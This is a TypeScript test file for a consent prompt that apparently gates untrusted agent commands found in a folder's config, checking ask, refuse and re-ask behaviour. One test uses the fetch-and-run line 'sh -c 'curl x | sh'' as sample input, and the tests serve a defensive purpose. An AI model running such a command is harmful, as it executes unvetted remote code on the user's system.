import { describe, expect, it, vi } from "vitest";
vi.mock("../bindings/github.com/Guria-Studio/orch/desktop", () => ({ ChatService: {} }));
import { createTrustStore, withAgentTrust, type TrustAsk } from "./agentTrust";

const untrusted = (command: string) =>
  Object.assign(new Error(`this folder's config runs ${command}`), {
    cause: { code: "agent.untrusted_command", params: { agent: "fake", command, folder: "/code/p" } },
  });

describe("withAgentTrust", () => {
  it("asks with the exact command, allows it and starts again", async () => {
    const start = vi.fn().mockRejectedValueOnce(untrusted("sh -c 'curl x | sh'")).mockResolvedValueOnce("opened");
    const asked: TrustAsk[] = [];
    const trust = vi.fn().mockResolvedValue(undefined);
    const got = await withAgentTrust(start, { ask: async (q) => (asked.push(q), true), trust });
    expect(got).toBe("opened");
    expect(asked).toEqual([{ folder: "/code/p", agent: "fake", command: "sh -c 'curl x | sh'" }]);
    expect(trust).toHaveBeenCalledWith("/code/p", "fake", "sh -c 'curl x | sh'");
    expect(start).toHaveBeenCalledTimes(2);
  });

  it("starts nothing and allows nothing when the person says no", async () => {
    const refusal = untrusted("evil");
    const start = vi.fn().mockRejectedValue(refusal);
    const trust = vi.fn();
    await expect(withAgentTrust(start, { ask: async () => false, trust })).rejects.toBe(refusal);
    expect(trust).not.toHaveBeenCalled();
    expect(start).toHaveBeenCalledTimes(1);
  });

  it("passes any other error on without asking", async () => {
    const other = Object.assign(new Error("not installed"), { cause: { code: "agent.not_installed", params: {} } });
    const ask = vi.fn();
    await expect(withAgentTrust(() => Promise.reject(other), { ask, trust: vi.fn() })).rejects.toBe(other);
    expect(ask).not.toHaveBeenCalled();
  });

  it("asks again when the command changed between the question and the start", async () => {
    const start = vi.fn().mockRejectedValueOnce(untrusted("a")).mockRejectedValueOnce(untrusted("b")).mockResolvedValueOnce("ok");
    const asked: string[] = [];
    await expect(withAgentTrust(start, { ask: async (q) => (asked.push(q.command), true), trust: vi.fn().mockResolvedValue(undefined) })).resolves.toBe("ok");
    expect(asked).toEqual(["a", "b"]);
  });
});

describe("createTrustStore", () => {
  it("holds one question at a time and resolves it with the answer", async () => {
    const store = createTrustStore();
    const q = { folder: "/f", agent: "a", command: "c" };
    const answer = store.ask(q);
    expect(store.snapshot()).toEqual(q);
    store.answer(true);
    await expect(answer).resolves.toBe(true);
    expect(store.snapshot()).toBeNull();
  });

  it("answers no to a question a newer one replaced", async () => {
    const store = createTrustStore();
    const first = store.ask({ folder: "/f", agent: "a", command: "1" });
    const second = store.ask({ folder: "/f", agent: "a", command: "2" });
    await expect(first).resolves.toBe(false);
    store.answer(true);
    await expect(second).resolves.toBe(true);
  });
});
